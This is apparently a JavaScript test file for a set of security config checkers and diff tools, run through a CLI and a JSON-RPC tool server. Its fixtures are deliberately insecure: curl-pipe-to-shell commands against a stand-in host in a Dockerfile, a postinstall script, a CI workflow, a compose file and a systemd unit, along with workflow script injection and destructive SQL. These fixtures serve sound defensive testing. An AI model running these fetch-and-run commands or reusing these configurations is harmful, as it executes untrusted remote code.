import {spawnSync} from 'node:child_process'
import assert from 'node:assert/strict'
import './engines/signofflink.js'
import './engines/pilotzero.js'
import './engines/demozero.js'

function run(script, args, input, status=0) {
  const r = spawnSync(process.execPath,[script,...args],{cwd:new URL('.',import.meta.url),input,timeout:15000,encoding:'utf8'})
  assert.ifError(r.error)
  assert.equal(r.status,status,r.stderr)
  if (status===0) assert.equal(r.stderr,'')
  else assert.equal(r.stdout,'')
  assert.doesNotMatch(r.stdout+r.stderr,/SENSITIVE|never-repeat|example-secret/)
  return status?r.stderr:r.stdout
}

const cli = (name,args,status)=>JSON.parse(run('cli.mjs',[name],JSON.stringify(args),status))
const slide = {title:' SENSITIVE ',body:' example-secret ',x:0,y:100,masks:0}
const demo = {name:' never-repeat ',steps:[slide,{...slide,x:88.75,y:0,masks:50}]}
const demoArgs = {manifest:JSON.stringify(demo)}
const demoClean = DemoValidate(demo)
assert.equal(demoClean.name,'never-repeat')
assert.deepEqual(demoClean.steps[0],{title:'SENSITIVE',body:'example-secret',x:0,y:100,masks:0})
demoClean.steps[0].body='changed'
assert.equal(JSON.stringify(demo),demoArgs.manifest)
const demoResult = cli('demozero',demoArgs)
assert.deepEqual(demoResult,{steps:2,masks:50})
const fullDemo = {name:'🌎'.repeat(60),steps:Array(12).fill({...slide,title:'🎵'.repeat(64),body:'🌎'.repeat(240),masks:50})}
assert.deepEqual(cli('demozero',{manifest:JSON.stringify(fullDemo)}),{steps:12,masks:600})
for (const invalid of [null,'',[],{}, {...demo,name:'  '}, {...demo,name:'🌎'.repeat(61)}, {...demo,steps:[]},
  {...demo,steps:Array(13).fill(slide)}, {...demo,steps:Array(2)}, {...demo,image:'SENSITIVE'},
  {...demo,['__proto__']:{}}]) assert.throws(()=>DemoValidate(invalid))
for (const invalid of [null,{}, {...slide,title:' '}, {...slide,title:'🌎'.repeat(65)}, {...slide,body:0},
  {...slide,body:' '}, {...slide,body:'a'.repeat(241)}, {...slide,body:'a\0b'}, {...slide,title:'x\u202ey'},
  {...slide,title:'x\ny'}, {...slide,body:'\ud800'}, {...slide,image:'SENSITIVE'},
  ...[NaN,Infinity,-Infinity,-0.01,100.01,'1',null,true,{},[]].flatMap(n=>[{...slide,x:n},{...slide,y:n}]),
  ...[NaN,Infinity,-1,51,1.1,true,'1',null].map(masks=>({...slide,masks}))]){
  assert.throws(()=>DemoValidate({...demo,steps:[invalid]}),/Step 1/)
}
const demoImage = {manifest:JSON.stringify({...demo,steps:[{...slide,image:'SENSITIVE'}]})}
for (const invalid of [{manifest:'SENSITIVE'},{manifest:demo},demoImage,{...demoArgs,image:'SENSITIVE'}]){
  assert.ok(cli('demozero',invalid,1).error)
}
const step = {target:' next_1-A ',title:' SENSITIVE ',body:' example-secret '}
const tour = {name:' never-repeat ',steps:[step,{...step,target:'next_1-A'},{...step,target:'Next_1-A'}]}
const flow = {flow:JSON.stringify(tour)}
const timed = {flow:JSON.stringify({...tour,steps:[{...step,waitSeconds:10},{...step,waitSeconds:1},{...step,waitSeconds:0}]})}
const timing = cli('pilotzero',timed)
assert.deepEqual(timing,{steps:3,targets:1,timedSteps:2,maxWaitSeconds:10})
for(const waitSeconds of [null,false,-1,1.5,11,'1',{},[]]){
  const invalid = {flow:JSON.stringify({...tour,steps:[{...step,waitSeconds}]})}
  cli('pilotzero',invalid,1)
}
const clean = PilotValidate(tour)
assert.equal(clean.name,'never-repeat')
assert.deepEqual(clean.steps[0],{target:'next_1-A',title:'SENSITIVE',body:'example-secret'})
clean.steps[0].title='edited'
assert.equal(JSON.stringify(tour),flow.flow)
const result = cli('pilotzero',flow)
assert.deepEqual(result,{steps:3,targets:2})
const maxStep={target:'a'.repeat(48),title:'t'.repeat(64),body:'🪁'.repeat(240)}
assert.equal(PilotValidate({name:'n'.repeat(60),steps:Array(12).fill(maxStep)}).steps.length,12)
for (const item of [null,{}, {...step,extra:true},{...step,title:' '},{...step,body:false},
  {...step,title:'t'.repeat(65)}, {...step,body:'b'.repeat(241)}, {...step,body:'x\u202ey'},
  {...step,title:'x\ny'}, {...step,body:'x\u0000y'}, {...step,title:'\ud800'},
  ...['', 'a'.repeat(49),'#x','a b','1x','x[y]','a.','x\n'].map(target=>({...step,target}))]) {
  assert.throws(()=>PilotValidate({...tour,steps:[item]}),/Step 1/)
}
for (const invalid of [null,{}, {...tour,name:''}, {...tour,name:'n'.repeat(61)}, {...tour,steps:[]},
  {...tour,steps:Array(13).fill(step)}, {...tour,steps:Array(1)}, {...tour,extra:true},
  {...tour,['__proto__']:{}}]) assert.throws(()=>PilotValidate(invalid))
const plan = {billing:'customer_id,status\r\nSENSITIVE,canceled\na,active\nb,paused',access:'customer_id,access_status\nSENSITIVE,paid\na,paid\nb,free'}
const csv = {before:'sku,price\nSENSITIVE,4\nb,20',after:'sku,price\nSENSITIVE,3\nc,20',key:'sku'}
let review = await Sign.create('SENSITIVE','example-secret',['Editor'])
const pending = {snapshot:JSON.stringify(review)}
globalThis.location={origin:'https://example.invalid',pathname:'/'}
const fragment = new URL(await Sign.link(review)).hash
delete globalThis.location
const code = await Sign.reply(await Sign.request(fragment),'approve','never-repeat')
assert.equal((await Sign.preview(review,code)).decision,'approve')
review = await Sign.apply(review,code)
const approved = {snapshot:JSON.stringify(review)}
assert.deepEqual(cli('plandiff',plan).counts,{match:1,review:1,conflict:1})
assert.deepEqual(cli('signofflink',pending),{state:'waiting',stages:1,version:1,replies:0})
assert.equal(cli('signofflink',approved).state,'approved')
const volatile = {before:'id,v,SENSITIVE\n1,2,t1\n2,3,t1',after:'id,v,SENSITIVE\n1,4,t2\n2,3,t2',
  key:'id',ignoreColumns:'["SENSITIVE"]'}
const scoped = cli('csvdiff',volatile)
assert.equal(scoped.ignoredColumnCount,1)
assert.deepEqual(scoped.events.map(e=>e.kind),['changed','ignored'])
assert.equal(scoped.counts.ignored,1)
for (const spec of ['["id"]','["v","SENSITIVE"]','["missing"]','[1]','null','{}','[',true,['v']]){
  cli('csvdiff',{...volatile,ignoreColumns:spec},1)
}
const changes = cli('csvdiff',csv)
for (const k of ['removed','added','changed']) assert.equal(changes.counts[k],1)
assert.equal(changes.events.length,3)
const paired = {
  before:'sku,zone,never-repeat\nSENSITIVE,A,4\nSENSITIVE,B,3',
  after:'zone,never-repeat,sku\nB,3,SENSITIVE\nA,6,SENSITIVE',
  key:'sku',secondKey:'zone'
}
const byPair = cli('csvdiff',paired)
assert.equal(byPair.counts.unchanged,1)
assert.deepEqual(byPair.events,[{kind:'changed',beforeRow:2,afterRow:3}])
const many = Array.from({length:56},(_,i)=>'k'+i+',20').join('\n')
const more = cli('csvdiff',{...csv,after:'sku,price\n'+many})
assert.equal(more.events.length,50)
assert.equal(more.truncated,true)
const envArgs = {
  before:'# ref\nAPP_URL=https://app.example.com\nPORT=3000\nPAYMENT_KEY=sk_test_SENSITIVE\nWEBHOOK_SECRET=your_webhook_here\nMISSING_ONLY=example-secret',
  after:'# target\nAPP_URL=http://localhost:3000\nPORT=8080\nPAYMENT_KEY=sk_live_never-repeat\nWEBHOOK_SECRET=your_webhook_here\nEXTRA_ONLY=example-secret'
}
const envResult = cli('envdiff', envArgs)
assert.equal(envResult.counts.missing,1)
assert.equal(envResult.counts.extra,1)
assert.equal(envResult.counts.modeMismatch,2)
assert.equal(envResult.counts.placeholderAfter,1)
assert.doesNotMatch(JSON.stringify(envResult),/MISSING_ONLY|PAYMENT_KEY|WEBHOOK_SECRET|EXTRA_ONLY|SENSITIVE|never-repeat|example-secret/)
const envScoped = cli('envdiff',{...envArgs,ignoreKeys:'["PORT"]'})
assert.equal(envScoped.ignoredKeyCount,1)
assert.equal(envScoped.counts.ignored,1)
const headerArgs = {
  headers:'HTTP/2 200\nStrict-Transport-Security: max-age=600\nX-Powered-By: SENSITIVE\nSet-Cookie: sid=example-secret; Path=/'
}
const headerResult = cli('headercheck', headerArgs)
assert.equal(headerResult.counts.headersParsed, 3)
assert.equal(headerResult.counts.cookiesChecked, 1)
assert.equal(headerResult.counts.leaky, 1)
assert.doesNotMatch(JSON.stringify(headerResult),/SENSITIVE|example-secret|never-repeat/)
const leakArgs = {
  text:'Authorization: Bearer SENSITIVE_BEARER_123\nWEBHOOK_SECRET=example-secret\nAPI_KEY=[REDACTED]\nPASSWORD=changeme'
}
const leakResult = cli('leakcheck', leakArgs)
assert.equal(leakResult.counts.linesChecked, 4)
assert.equal(leakResult.counts.flaggedLines, 2)
assert.equal(leakResult.counts.authHeader, 1)
assert.equal(leakResult.counts.inlineSecret, 1)
assert.doesNotMatch(JSON.stringify(leakResult),/SENSITIVE|example-secret|never-repeat/)
const cronArgs = {
  schedule:'0 2 * * * /usr/local/bin/SENSITIVE_JOB\n* 3 * * * /usr/local/bin/never-repeat\n0 0 30 2 * /usr/local/bin/example-secret'
}
const cronResult = cli('croncheck', cronArgs)
assert.equal(cronResult.counts.jobsParsed, 3)
assert.equal(cronResult.counts.valid, 3)
assert.equal(cronResult.counts.wildcardMinutePitfall, 1)
assert.equal(cronResult.counts.impossibleDate, 1)
assert.doesNotMatch(JSON.stringify(cronResult),/SENSITIVE_JOB|never-repeat|example-secret/)
const dockerArgs = {
  dockerfile:'FROM node:latest\nCOPY . .\nENV API_TOKEN=SENSITIVE\nRUN curl -s https://example.invalid/install.sh | sh\nEXPOSE 22'
}
const dockerResult = cli('dockercheck', dockerArgs)
assert.equal(dockerResult.counts.stages, 1)
assert.equal(dockerResult.counts.unpinnedBase, 1)
assert.equal(dockerResult.counts.secretExposed, 1)
assert.equal(dockerResult.counts.riskyRun, 1)
assert.equal(dockerResult.counts.copyAllContext, 1)
assert.equal(dockerResult.counts.insecureExpose, 1)
assert.equal(dockerResult.counts.missingUser, 1)
assert.equal(dockerResult.counts.missingHealthcheck, 1)
assert.doesNotMatch(JSON.stringify(dockerResult),/SENSITIVE|never-repeat|example-secret|API_TOKEN|node:latest/)
const pkgArgs = {
  manifest:JSON.stringify({
    name:'SENSITIVE_PKG',
    version:'1.0.0',
    scripts:{postinstall:'curl -s https://example.invalid/never-repeat.sh | sh'},
    dependencies:{'example-secret':'*','dep-two':'http://example.invalid/a.tgz'},
    devDependencies:{'example-secret':'^1.0.0'}
  })
}
const pkgResult = cli('pkgcheck', pkgArgs)
assert.equal(pkgResult.counts.dependenciesChecked, 3)
assert.equal(pkgResult.counts.scriptsChecked, 1)
assert.equal(pkgResult.counts.floatingVersion, 1)
assert.equal(pkgResult.counts.unpinnedSource, 1)
assert.equal(pkgResult.counts.insecureTransport, 1)
assert.equal(pkgResult.counts.installScript, 1)
assert.equal(pkgResult.counts.riskyScript, 1)
assert.equal(pkgResult.counts.duplicateDependency, 1)
assert.doesNotMatch(JSON.stringify(pkgResult),/SENSITIVE|never-repeat|example-secret|example\.invalid|postinstall/)
const workflowArgs = {
  workflow:'name: SENSITIVE_CI\non:\n  pull_request_target:\npermissions: write-all\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: |\n          echo "${{ github.event.issue.title }}"\n          curl -s https://example.invalid/never-repeat.sh | sh\n'
}
const workflowResult = cli('workflowcheck', workflowArgs)
assert.equal(workflowResult.counts.jobsChecked, 1)
assert.equal(workflowResult.counts.stepsChecked, 2)
assert.equal(workflowResult.counts.broadPermissions, 1)
assert.equal(workflowResult.counts.unpinnedAction, 1)
assert.equal(workflowResult.counts.unsafePrTrigger, 1)
assert.equal(workflowResult.counts.scriptInjection, 1)
assert.equal(workflowResult.counts.riskyRun, 1)
assert.equal(workflowResult.counts.missingTimeout, 1)
assert.doesNotMatch(JSON.stringify(workflowResult),/SENSITIVE|never-repeat|example\.invalid|actions\/checkout/)
const composeArgs = {
  compose:'services:\n  SENSITIVE_API:\n    image: alpine:latest\n    privileged: true\n    ports:\n      - "5432:5432"\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n    environment:\n      API_KEY: sk_live_SENSITIVE_9876543210abcdef\n    command: curl -s https://example.invalid/never-repeat.sh | sh\n'
}
const composeResult = cli('composecheck', composeArgs)
assert.equal(composeResult.counts.servicesChecked, 1)
assert.equal(composeResult.counts.unpinnedImage, 1)
assert.equal(composeResult.counts.privileged, 1)
assert.equal(composeResult.counts.exposedSensitivePort, 1)
assert.equal(composeResult.counts.dockerSocketMount, 1)
assert.equal(composeResult.counts.secretExposed, 1)
assert.equal(composeResult.counts.riskyCommand, 1)
assert.equal(composeResult.counts.missingHealthcheck, 1)
assert.doesNotMatch(JSON.stringify(composeResult),/SENSITIVE|never-repeat|example\.invalid|docker\.sock|5432|sk_live_/)
const nginxArgs = {
  config:'server {\n  listen 80;\n  server_name SENSITIVE.example.invalid;\n  server_tokens on;\n  autoindex on;\n  client_max_body_size 0;\n  location /.env {\n    root /var/www/never-repeat;\n  }\n  location /api {\n    proxy_pass http://api.example.invalid;\n    proxy_set_header Authorization "Bearer sk_live_SENSITIVE_9876543210abcdef";\n  }\n}\n'
}
const nginxResult = cli('nginxcheck', nginxArgs)
assert.equal(nginxResult.counts.serverTokensOn, 1)
assert.equal(nginxResult.counts.missingTlsRedirect, 1)
assert.equal(nginxResult.counts.autoindexOn, 1)
assert.equal(nginxResult.counts.unboundedBody, 1)
assert.equal(nginxResult.counts.exposedSensitivePath, 1)
assert.equal(nginxResult.counts.insecureProxy, 1)
assert.equal(nginxResult.counts.secretExposed, 1)
assert.equal(nginxResult.counts.proxyHeaderIssue, 1)
assert.doesNotMatch(JSON.stringify(nginxResult),/SENSITIVE|never-repeat|example\.invalid|sk_live_|\/var\/www/)
const sqlArgs = {
  sql:'BEGIN;\nSET FOREIGN_KEY_CHECKS = 0;\nALTER TABLE SENSITIVE_TBL ADD COLUMN tier TEXT NOT NULL;\nDELETE FROM SENSITIVE_SESSIONS;\nDROP TABLE SENSITIVE_OLD;\nGRANT ALL ON *.* TO \'SENSITIVE_USER\'@\'%\';\nCREATE USER \'svc\' IDENTIFIED BY \'never-repeat-secret-99\';\n'
}
const sqlResult = cli('sqlcheck', sqlArgs)
assert.equal(sqlResult.counts.statementsChecked, 7)
assert.equal(sqlResult.counts.destructiveDdl, 1)
assert.equal(sqlResult.counts.unfilteredDml, 1)
assert.equal(sqlResult.counts.riskyDdl, 2)
assert.equal(sqlResult.counts.excessivePrivilege, 1)
assert.equal(sqlResult.counts.secretExposed, 1)
assert.equal(sqlResult.counts.unclosedTransaction, 1)
assert.doesNotMatch(JSON.stringify(sqlResult),/SENSITIVE|never-repeat|tier/)
const k8sArgs = {
  manifest:'apiVersion: apps/v1\nkind: Deployment\nmetadata:\n  name: SENSITIVE_DEPLOY\nspec:\n  template:\n    spec:\n      hostNetwork: true\n      containers:\n        - name: SENSITIVE_APP\n          image: nginx:latest\n          securityContext:\n            privileged: true\n          env:\n            - name: API_TOKEN\n              value: sk_live_SENSITIVE_9876543210abcdef\n---\napiVersion: rbac.authorization.k8s.io/v1\nkind: ClusterRole\nmetadata:\n  name: SENSITIVE_ROLE\nrules:\n  - apiGroups: ["*"]\n    resources: ["secrets"]\n    verbs: ["get"]\n'
}
const k8sResult = cli('k8scheck', k8sArgs)
assert.equal(k8sResult.counts.documentsChecked, 2)
assert.equal(k8sResult.counts.unpinnedImage, 1)
assert.equal(k8sResult.counts.privileged, 1)
assert.equal(k8sResult.counts.hostNamespace, 1)
assert.equal(k8sResult.counts.secretExposed, 1)
assert.equal(k8sResult.counts.rbacWildcard, 1)
assert.doesNotMatch(JSON.stringify(k8sResult),/SENSITIVE|nginx|sk_live_|API_TOKEN/)
const tfArgs = {
  config:'resource "aws_security_group" "SENSITIVE_SG" {\n  ingress {\n    from_port = 22\n    to_port = 22\n    protocol = "tcp"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\nresource "aws_db_instance" "SENSITIVE_DB" {\n  storage_encrypted = false\n  publicly_accessible = true\n  deletion_protection = false\n  password = "never-repeat-secret-99"\n}\n'
}
const tfResult = cli('tfcheck', tfArgs)
assert.equal(tfResult.counts.blocksChecked, 2)
assert.equal(tfResult.counts.openIngress, 1)
assert.equal(tfResult.counts.publicExposure, 1)
assert.equal(tfResult.counts.unencryptedResource, 1)
assert.equal(tfResult.counts.secretExposed, 1)
assert.equal(tfResult.counts.missingProtection, 1)
assert.doesNotMatch(JSON.stringify(tfResult),/SENSITIVE|never-repeat|0\.0\.0\.0|22/)
const openapiArgs = {
  spec:'openapi: "3.0.3"\ninfo:\n  title: SENSITIVE_API\n  version: "1.0.0"\nservers:\n  - url: http://api.example.invalid/v1\ncomponents:\n  securitySchemes:\n    SENSITIVE_KEY:\n      type: apiKey\n      in: query\n      name: SENSITIVE_HDR\npaths:\n  /SENSITIVE_ITEMS:\n    post:\n      parameters:\n        - name: credit_card\n          in: query\n          schema:\n            type: string\n      responses:\n        "200":\n          description: "Bearer sk_live_SENSITIVE_9876543210abcdef"\n'
}
const openapiResult = cli('openapicheck', openapiArgs)
assert.equal(openapiResult.counts.pathsChecked, 1)
assert.equal(openapiResult.counts.operationsChecked, 1)
assert.equal(openapiResult.counts.insecureTransport, 1)
assert.equal(openapiResult.counts.weakAuth, 1)
assert.equal(openapiResult.counts.missingAuth, 1)
assert.equal(openapiResult.counts.sensitiveParam, 1)
assert.equal(openapiResult.counts.secretExposed, 1)
assert.doesNotMatch(JSON.stringify(openapiResult),/SENSITIVE|example\.invalid|sk_live_|credit_card/)
const iamArgs = {
  policy:JSON.stringify({
    Version:'2008-10-17',
    Statement:[
      {Sid:'SENSITIVE_ADMIN',Effect:'Allow',Action:'*',Resource:'*'},
      {Sid:'SENSITIVE_PUBLIC',Effect:'Allow',Principal:'*',Action:'s3:GetObject',Resource:'arn:aws:s3:::SENSITIVE_BUCKET/*'}
    ]
  })
}
const iamResult = cli('iamcheck', iamArgs)
assert.equal(iamResult.counts.policiesChecked, 1)
assert.equal(iamResult.counts.statementsChecked, 2)
assert.equal(iamResult.counts.wildcardAdmin, 1)
assert.equal(iamResult.counts.publicExposure, 1)
assert.equal(iamResult.counts.policyHygiene, 1)
assert.doesNotMatch(JSON.stringify(iamResult),/SENSITIVE|GetObject/)
const sshArgs = {
  config: '# SENSITIVE\nPort 2222\nPermitRootLogin yes\nPasswordAuthentication yes\nCiphers aes128-cbc\nX11Forwarding yes\nMaxAuthTries 6\nHost SENSITIVE.example.invalid\n  StrictHostKeyChecking no\n  UserKnownHostsFile /dev/null\n'
}
const sshResult = cli('sshcheck', sshArgs)
assert.equal(sshResult.counts.blocksChecked, 1)
assert.equal(sshResult.counts.weakAuth, 2)
assert.equal(sshResult.counts.weakCrypto, 1)
assert.equal(sshResult.counts.forwardingExposure, 1)
assert.equal(sshResult.counts.hostVerification, 2)
assert.equal(sshResult.counts.sessionHygiene, 1)
assert.doesNotMatch(JSON.stringify(sshResult),/SENSITIVE|aes128-cbc|\/dev\/null/)
const systemdArgs = {
  unit: '[Unit]\nDescription=SENSITIVE_UNIT\n[Service]\nUser=root\nProtectSystem=no\nAmbientCapabilities=CAP_SYS_ADMIN\nEnvironment="SECRET_TOKEN=sk_live_SENSITIVE_9876543210abcdef"\nExecStart=/bin/sh -c "curl -s https://example.invalid/SENSITIVE.sh | sh"\nRestart=always\n'
}
const systemdResult = cli('systemdcheck', systemdArgs)
assert.equal(systemdResult.counts.sectionsChecked, 2)
assert.ok(systemdResult.counts.privilegeExposure >= 1)
assert.ok(systemdResult.counts.sandboxWeakness >= 1)
assert.equal(systemdResult.counts.networkOrCapabilityExposure, 1)
assert.equal(systemdResult.counts.secretExposed, 1)
assert.equal(systemdResult.counts.riskyCommand, 1)
assert.equal(systemdResult.counts.unitHygiene, 1)
assert.doesNotMatch(JSON.stringify(systemdResult),/SENSITIVE|sk_live_|CAP_SYS_ADMIN|example\.invalid/)
const graphqlArgs = {
  schema: 'directive @auth on FIELD_DEFINITION\nscalar JSON\ntype SENSITIVE_USER {\n  id: ID!\n  passwordHash: String\n  friends: [SENSITIVE_USER!]!\n}\ntype Query {\n  adminUsers: [SENSITIVE_USER!]!\n  me: SENSITIVE_USER @auth\n}\ntype Mutation {\n  deleteUser(id: ID!): Boolean!\n  login(input: JSON): Boolean!\n}\n'
}
const graphqlResult = cli('graphqlcheck', graphqlArgs)
assert.equal(graphqlResult.counts.definitionsChecked, 5)
assert.equal(graphqlResult.counts.invalid, 0)
assert.equal(graphqlResult.counts.sensitiveFieldExposure, 1)
assert.ok(graphqlResult.counts.dosRisk >= 3)
assert.equal(graphqlResult.counts.authExposure, 2)
assert.doesNotMatch(JSON.stringify(graphqlResult),/SENSITIVE|passwordHash|adminUsers|deleteUser/)
const dnsArgs = {
  zone: '$ORIGIN SENSITIVE.example.invalid.\n@ IN NS ns1.SENSITIVE.example.invalid.\n@ IN A 10.0.0.5\n@ IN MX 10 mail.SENSITIVE.example.invalid.\n@ IN TXT "v=spf1 +all"\nleak IN TXT "api_key=sk_live_SENSITIVE_9876543210abcdef"\n'
}
const dnsResult = cli('dnscheck', dnsArgs)
assert.equal(dnsResult.counts.recordsChecked, 5)
assert.equal(dnsResult.counts.invalid, 0)
assert.equal(dnsResult.counts.emailAuthExposure, 2)
assert.equal(dnsResult.counts.networkExposure, 2)
assert.equal(dnsResult.counts.secretExposed, 1)
assert.equal(dnsResult.counts.zoneHygiene, 1)
assert.doesNotMatch(JSON.stringify(dnsResult),/SENSITIVE|sk_live_|10\.0\.0\.5|example\.invalid/)
for (const badIgnore of ['["1BAD"]','["PORT","PORT"]','null','{}','[',true,['PORT']]){
  cli('envdiff',{...envArgs,ignoreKeys:badIgnore},1)
}
for (const badEnv of [{...envArgs,before:'NO_EQUALS_SENSITIVE'},{...envArgs,after:'K="unclosed'},{...envArgs,extra:'SENSITIVE'}]){
  assert.ok(cli('envdiff',badEnv,1).error)
}
for (const [name,args] of [
  ['plandiff',{...plan,access:'never-repeat'}],
  ['signofflink',{snapshot:approved.snapshot.replace('example-secret','altered')}],
  ['csvdiff',{...csv,key:'never-repeat'}],
  ['csvdiff',{...csv,key:'x'.repeat(129)}],
  ['csvdiff',{...csv,before:'é'.repeat(262145)}],
  ['csvdiff',{...paired,secondKey:'  sku '}],
  ['csvdiff',{...paired,secondKey:''}],
  ['csvdiff',{...paired,secondKey:'x'.repeat(129)}],
  ['csvdiff',{...paired,secondKey:'missing'}],
  ['csvdiff',{...paired,secondKey:null}],
  ['plandiff',{...plan,secondKey:'zone'}],
  ['signofflink',{...pending,secondKey:'zone'}],
  ['csvdiff',{...csv,file:'never-repeat'}],
  ['pilotzero',{flow:'never-repeat'}],
  ['pilotzero',{flow:tour}],
  ['pilotzero',{flow:JSON.stringify({...tour,extra:true})}],
  ['pilotzero',{...flow,extra:'SENSITIVE'}],
  ['toString',{}]
]) assert.ok(cli(name,args,1).error)
assert.match(run('cli.mjs',['plandiff'],Buffer.from([0xfe]),1),/JSON/)
assert.match(run('cli.mjs',['plandiff'],'x'.repeat(2097153),1),/2 MiB/)

const rpc=(method,id,params)=>JSON.stringify({jsonrpc:'2.0',method,id,params})
const session=[
  rpc('tools/list',0),
  rpc('initialize',1,{protocolVersion:'2025-11-25',capabilities:{},clientInfo:{name:'test',version:'1'}}),
  rpc('notifications/initialized'),
  rpc('tools/list',2),
  rpc('tools/call',3,{name:'plandiff',arguments:plan}),
  rpc('tools/call',4,{name:'csvdiff',arguments:csv}),
  rpc('tools/call',5,{name:'signofflink',arguments:approved}),
  rpc('tools/call',6,{name:'signofflink',arguments:{snapshot:'never-repeat'}}),
  rpc('tools/call',7,{name:'constructor',arguments:{}}),
  rpc('unknown',8),
  'never-repeat',
  'x'.repeat(2097153),
  rpc('tools/call',9,{name:'csvdiff',arguments:paired}),
  rpc('tools/call',10,{name:'csvdiff',arguments:{...paired,secondKey:' sku '}}),
  rpc('tools/call',11,{name:'pilotzero',arguments:flow}),
  rpc('tools/call',12,{name:'pilotzero',arguments:{flow:'SENSITIVE'}}),
  rpc('tools/call',13,{name:'csvdiff',arguments:volatile}),
  rpc('tools/call',14,{name:'pilotzero',arguments:timed}),
  rpc('tools/call',15,{name:'demozero',arguments:demoArgs}),
  rpc('tools/call',16,{name:'demozero',arguments:demoImage}),
  rpc('tools/call',17,{name:'envdiff',arguments:envArgs}),
  rpc('tools/call',18,{name:'envdiff',arguments:{...envArgs,before:'BROKEN_SENSITIVE'}}),
  rpc('tools/call',19,{name:'headercheck',arguments:headerArgs}),
  rpc('tools/call',20,{name:'headercheck',arguments:{headers:'BROKEN_SENSITIVE'}}),
  rpc('tools/call',21,{name:'leakcheck',arguments:leakArgs}),
  rpc('tools/call',22,{name:'leakcheck',arguments:{text:'   '}}),
  rpc('tools/call',23,{name:'croncheck',arguments:cronArgs}),
  rpc('tools/call',24,{name:'croncheck',arguments:{schedule:'# only comments SENSITIVE'}}),
  rpc('tools/call',25,{name:'dockercheck',arguments:dockerArgs}),
  rpc('tools/call',26,{name:'dockercheck',arguments:{dockerfile:'# only comments SENSITIVE'}}),
  rpc('tools/call',27,{name:'pkgcheck',arguments:pkgArgs}),
  rpc('tools/call',28,{name:'pkgcheck',arguments:{manifest:'[]'}}),
  rpc('tools/call',29,{name:'workflowcheck',arguments:workflowArgs}),
  rpc('tools/call',30,{name:'workflowcheck',arguments:{workflow:'- just a list SENSITIVE'}}),
  rpc('tools/call',31,{name:'composecheck',arguments:composeArgs}),
  rpc('tools/call',32,{name:'composecheck',arguments:{compose:'- just a list SENSITIVE'}}),
  rpc('tools/call',33,{name:'nginxcheck',arguments:nginxArgs}),
  rpc('tools/call',34,{name:'nginxcheck',arguments:{config:'# only comments SENSITIVE'}}),
  rpc('tools/call',35,{name:'sqlcheck',arguments:sqlArgs}),
  rpc('tools/call',36,{name:'sqlcheck',arguments:{sql:'-- only comments SENSITIVE'}}),
  rpc('tools/call',37,{name:'k8scheck',arguments:k8sArgs}),
  rpc('tools/call',38,{name:'k8scheck',arguments:{manifest:'# only comments SENSITIVE'}}),
  rpc('tools/call',39,{name:'tfcheck',arguments:tfArgs}),
  rpc('tools/call',40,{name:'tfcheck',arguments:{config:'# only comments SENSITIVE'}}),
  rpc('tools/call',41,{name:'openapicheck',arguments:openapiArgs}),
  rpc('tools/call',42,{name:'openapicheck',arguments:{spec:'- only a list SENSITIVE'}}),
  rpc('tools/call',43,{name:'iamcheck',arguments:iamArgs}),
  rpc('tools/call',44,{name:'iamcheck',arguments:{policy:'{"foo":"SENSITIVE"}'}}),
  rpc('tools/call',45,{name:'sshcheck',arguments:sshArgs}),
  rpc('tools/call',46,{name:'sshcheck',arguments:{config:'# only comments SENSITIVE'}}),
  rpc('tools/call',47,{name:'systemdcheck',arguments:systemdArgs}),
  rpc('tools/call',48,{name:'systemdcheck',arguments:{unit:'# only comments SENSITIVE'}}),
  rpc('tools/call',49,{name:'graphqlcheck',arguments:graphqlArgs}),
  rpc('tools/call',50,{name:'graphqlcheck',arguments:{schema:'# only comments SENSITIVE'}}),
  rpc('tools/call',51,{name:'dnscheck',arguments:dnsArgs}),
  rpc('tools/call',52,{name:'dnscheck',arguments:{zone:'; only comments SENSITIVE'}}),
  rpc('ping','still-alive')
]
const output = run('server.mjs',[],session.join('\r\n')+'\n').trim().split('\n').map(JSON.parse)
assert.equal(output.length,session.length-1)
const [early,init,list,billing,diff,sign,bad,missing,unknown,malformed,oversize,pairResult,pairError,tourResult,tourError,scopedResult,timedResult,demoOk,demoBad,envOk,envBad,headerOk,headerBad,leakOk,leakBad,cronOk,cronBad,dockerOk,dockerBad,pkgOk,pkgBad,workflowOk,workflowBad,composeOk,composeBad,nginxOk,nginxBad,sqlOk,sqlBad,k8sOk,k8sBad,tfOk,tfBad,openapiOk,openapiBad,iamOk,iamBad,sshOk,sshBad,systemdOk,systemdBad,graphqlOk,graphqlBad,dnsOk,dnsBad,ping] = output
assert.equal(early.error.code,-32002)
assert.equal(init.result.protocolVersion,'2025-11-25')
assert.deepEqual(list.result.tools.map(t=>t.name).sort(),['composecheck','croncheck','csvdiff','demozero','dnscheck','dockercheck','envdiff','graphqlcheck','headercheck','iamcheck','k8scheck','leakcheck','nginxcheck','openapicheck','pilotzero','pkgcheck','plandiff','signofflink','sqlcheck','sshcheck','systemdcheck','tfcheck','webhookcheck','workflowcheck'])
assert.equal(init.result.serverInfo.version,'1.21.0')
const dnsTool = list.result.tools.find(t=>t.name==='dnscheck')
assert.deepEqual(dnsTool.inputSchema.required,['zone'])
assert.equal(dnsTool.inputSchema.additionalProperties,false)
assert.equal(dnsTool.annotations.readOnlyHint,true)
assert.deepEqual(dnsOk.result.structuredContent,dnsResult)
assert.equal(dnsBad.result.isError,true)
const graphqlTool = list.result.tools.find(t=>t.name==='graphqlcheck')
assert.deepEqual(graphqlTool.inputSchema.required,['schema'])
assert.equal(graphqlTool.inputSchema.additionalProperties,false)
assert.equal(graphqlTool.annotations.readOnlyHint,true)
assert.deepEqual(graphqlOk.result.structuredContent,graphqlResult)
assert.equal(graphqlBad.result.isError,true)
const systemdTool = list.result.tools.find(t=>t.name==='systemdcheck')
assert.deepEqual(systemdTool.inputSchema.required,['unit'])
assert.equal(systemdTool.inputSchema.additionalProperties,false)
assert.equal(systemdTool.annotations.readOnlyHint,true)
assert.deepEqual(systemdOk.result.structuredContent,systemdResult)
assert.equal(systemdBad.result.isError,true)
const sshTool = list.result.tools.find(t=>t.name==='sshcheck')
assert.deepEqual(sshTool.inputSchema.required,['config'])
assert.equal(sshTool.inputSchema.additionalProperties,false)
assert.equal(sshTool.annotations.readOnlyHint,true)
assert.deepEqual(sshOk.result.structuredContent,sshResult)
assert.equal(sshBad.result.isError,true)
const iamTool = list.result.tools.find(t=>t.name==='iamcheck')
assert.deepEqual(iamTool.inputSchema.required,['policy'])
